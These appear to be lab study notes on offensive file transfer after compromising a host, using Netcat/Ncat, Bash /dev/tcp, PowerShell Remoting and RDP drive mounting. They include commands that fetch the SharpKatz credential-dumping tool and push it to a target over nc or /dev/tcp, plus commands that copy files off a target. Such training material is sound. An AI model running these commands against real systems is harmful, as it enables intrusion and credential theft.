
## Netcat

[Netcat](https://sectools.org/tool/netcat/) (often abbreviated to `nc`) is a computer networking utility for reading from and writing to network connections using TCP or UDP, which means that we can use it for file transfer operations.

### Netcat vs Ncat

**Netcat** is the _classic_ command-line networking tool.

**Ncat** is a _modern rewrite_ of Netcat, developed by the **Nmap project**.  
It keeps all the old functionality _and adds a ton more._


## File Transfer with Netcat and Ncat

#### Setting

Assuming that we have gotten access to a target using a RCE vuln. Now we need to transfer a file to enumerate the OS for PrivEsc. We can perform the file transfer using **`Netcat`**.  Lets assume the file we want to transfer is `SharpKatz.exe`

- For this first we start `Netcat` on the compromised machine as below:
`nc -l -p 8000 > SharpKatz.exe`
Here we use `-l` switch to specify that this machine is in listening mode only on `-p 8000` and any input received will be output to the file `SharpKatz.exe`.

- We can further use the `--recv-only` flag to specify that the machine can close the connection once the file transfer is finished.

#### Ncat-Compromised Machine - Listening on Port 8000

`ncat -l -p 8000 --recv-only > SharpKatz.exe`

- From our attack host, we'll connect to the compromised machine on port 8000 using Netcat and send the file [SharpKatz.exe](https://github.com/Flangvik/SharpCollection/raw/master/NetFramework_4.7_x64/SharpKatz.exe) as input to Netcat. 

- The option `-q 0` will tell Netcat to close the connection once it finishes. That way, we'll know when the file transfer was completed.

#### Netcat-Attack Host- Sending File to Compromised machine

```
wget -q 

https://github.com/Flangvik/SharpCollection/raw/master/NetFramework_4.7_x64/SharpKatz.exe

nc -q 0 192.168.49.128 8000 < SharpKatz.exe
```

- On our `Attack Host` we can opt for `--send-only` rather than `-q`. The `--send-ony` flag, when used in both connect and liste modes, prompts Ncat to terminate once its input is exhausted.

#### Ncat-Attack Host-Sending File to Compromised machine

```
wget -q 

https://github.com/Flangvik/SharpCollection/raw/master/NetFramework_4.7_x64/SharpKatz.exe

ncat -send-only 192.168.49.128 8000 < SharpKatz.exe
```

### Scenario 2 - Firewall blocking inbound connections on a Compromised Machine

#### Attack Host-Sending as Input to Netcat

`sudo nc -l -p 443 -q 0 < SharpKatz.exe`

#### Compromised Machine Connect to Netcat to Receive the File 

`nc 192.168.49.128 443 > SharpKatz.exe`

#### Attack Host - Sending File as Input to Ncat

`sudo ncat -l -p 443 --send-only < SharpKatz.exe`

#### Compromised Machine Connect to Ncat to Receive the File
`ncat 192.168.49.128 443 --recv-only > SharpKatz.exe`

### Scenario 3 - We dont have Ncat or Netcat on the compromised machine

- If we don't have Netcat or Ncat on our compromised machine, Bash supports read/write operations on a pseudo-device file [/dev/TCP/](https://tldp.org/LDP/abs/html/devref1.html).
- Writing to this particular file makes Bash open a TCP connection to `host:port`, and this feature may be used for file transfers.

#### Netcat - Sending File as Input to Netcat

`sudo nc -l -p 443 -q 0 < SharpKatz.exe`

#### Ncat-Sending File as Input to Ncat

`sudo ncat -l -p 443 --send-only < SharpKatz.exe`

#### Compromised Machine Connecting to Netcat Using /dev/tcp to Receive the File

`cat < /dev/tcp/192.168.49.128/443 > SharpKatz.exe`

### PowerShell Session File Transfer

- When services like HTTP, HTTPS or SMB are unavilable we can use [PowerShell Remoting](https://docs.microsoft.com/en-us/powershell/scripting/learn/remoting/running-remote-commands?view=powershell-7.2), aka WinRM, to perform file transfer operations.
- [PowerShell Remoting](https://docs.microsoft.com/en-us/powershell/scripting/learn/remoting/running-remote-commands?view=powershell-7.2) allows us to execute scripts or commands on a remote computer using PowerShell sessions.
- Administrators commonly use PowerShell Remoting to manage remote computers in a network, and we can also use it for file transfer operations.
- By default, enabling PowerShell remoting creates both an HTTP and an HTTPS listener.
- The listeners run on default ports TCP/5985 for HTTP and TCP/5986 for HTTPS.
- To create a PowerShell Remoting session on a remote computer, we will need administrative access, be a member of the `Remote Management Users` group, or have explicit permissions for PowerShell Remoting in the session configuration.

### Scenario - Transfer a file from DC01(attacker) to Database01(compromised) Hosts

We have a session as `Administrator` in `DC01`, the user has administrative rights on `DATABASE01`, and PowerShell Remoting is enabled.

```
PS C:\htb> whoami

htb\administrator

PS C:\htb> hostname

DC01
```

```
PS C:\htb> Test-NetConnection -ComputerName DATABASE01 -Port 5985

ComputerName     : DATABASE01
RemoteAddress    : 192.168.1.101
RemotePort       : 5985
InterfaceAlias   : Ethernet0
SourceAddress    : 192.168.1.100
TcpTestSucceeded : True
```

**Note**:-  Because this session already has privileges over `DATABASE01`, we don't need to specify credentials.

#### Create a PowerShell Remoting Session to `Database01`

```
PS C:\htb> $Session = New-PSSession -ComputerName DATABASE01
```

#### Copy samplefile.txt from our Localhost to the `DATABASE01` Session

We can use the `Copy-Item` cmdlet to copy a file from our local machine `DC01` to the `DATABASE01` session we have `$Session` or vice versa.

```
PS C:\htb> Copy-Item -Path C:\samplefile.txt -ToSession $Session -Destination C:\Users\Administrator\Desktop\
```

#### Copy DATABASE.txt from `DATABASE01` Session to our Localhost

```
PS C:\htb> Copy-Item -Path "C:\Users\Administrator\Desktop\DATABASE.txt" -Destination C:\ -FromSession $Session
```

### RDP 

- We can transfer files using RDP by copying and pasting. We can right-click and copy a file from the Windows machine we connect to and paste it into the RDP session.
- If we are connected from Linux, we can use `xfreerdp` or `rdesktop`.
- As an alternative to copy and paste, we can mount a local resource on the target RDP server. `rdesktop` or `xfreerdp` can be used to expose a local folder in the remote RDP session.

#### Mounting a Linux Folder Using rdesktop

`rdesktop 10.10.10.132 -d HTB -u administrator -p 'Password0@' -r disk:linux='/home/user/rdesktop/files`

#### Mounting a Linux Folder Using xfreerdp

```
Kage2519@htb[/htb]$ xfreerdp /v:10.10.10.132 /d:HTB /u:administrator /p:'Password0@' /drive:linux,/home/plaintext/htb/academy/filetransfer
```


**Note**:- To access the directory, we can connect to `\\tsclient\`, allowing us to transfer files to and from the RDP session.

![[tsclient.jpg]]

Alternatively, from Windows, the native [mstsc.exe](https://docs.microsoft.com/en-us/windows-server/administration/windows-commands/mstsc) remote desktop client can be used.

![[rdp.webp]]

After selecting the drive, we can interact with it in the remote session that follows.

**Note:** This drive is not accessible to any other users logged on to the target computer, even if they manage to hijack the RDP session.